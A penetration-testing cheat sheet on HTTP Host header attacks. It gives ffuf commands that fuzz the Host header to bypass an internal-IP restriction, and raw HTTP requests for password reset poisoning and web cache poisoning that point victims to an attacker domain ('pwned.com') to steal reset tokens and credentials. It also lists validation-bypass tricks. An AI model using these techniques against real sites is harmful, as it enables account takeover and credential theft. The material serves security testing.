# HTTP Host Header Attacks

## Override Headers

Here are some headers that can be used to bypass certain functionalities:

- X-Forwarded-Host

- X-HTTP-Host-Override

- Forwarded

- X-Host

- X-Forwarded-Server

### 1) Authentication Bypass

One example is if a restricted page accepts access from only internal IP addresses.

Here is an example on how to achieve this:

#### Fuzzing

Create a wordlist of a private IP address range (example is 192.168.0.0-192.168.255.255)

```
for a in {1..255};do
    for b in {1..255};do
        echo "192.168.$a.$b" >> ips.txt
    done
done
```

Fuzz the host header for IP addresses that bypass the host header check

```
ffuf -u https://domain.local/admin.php -w ips.txt -H 'Host: FUZZ'
```

### 2) Password Reset Poisoning

Test for a potential host header injection by manipulating the host header value to check whether the web application uses this manipulated host header to construct absolute links

Tool: https://github.com/projectdiscovery/interactsh

```
GET /login.php HTTP/1.1
Host: pwned.com
```

To successfully exploit password reset poisoning, we need to send a password reset request with the email of the victim and a manipulated host header that points to a domain under our control. 

Manipulated header:

```
POST /reset.php HTTP/1.1
Host: pwned.com
Content-Length: 45
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=r9e87f89e7feev9g7

Username=victim%40domain.local&Submit=Login
```

Then if the victim clicks the link, see that on our interactsh tool, we get a response with the password reset token we can use to own the victim account.

### 3) Web Cache Poisoning

Check if the host header is keyed

```
GET /login.php HTTP/1.1
Host: domain.local
```

Inject an override header to see if it is unkeyed. Use a fresh value for the host header to act as a cache buster

```
GET /login.php HTTP/1.1
Host: whatevervalue.local
X-Forwarded-Host: pwned.com
```

If it is vulnerable to web cache poisoning, use the interactsh app to log the victim's request to capture their credentials. Send the request twice and ensure that the second request is a cache hit.

### 4) Host Header Validation Bypass

In your host header injection, you can use a different port or a subdomain to bypass validation checks. In blacklist scenarios, you can use localhost or 127.0.0.1, or even an IP address in hexadecimal encoding.

**Example**

```
ping 0x7f000001 -c 1
```
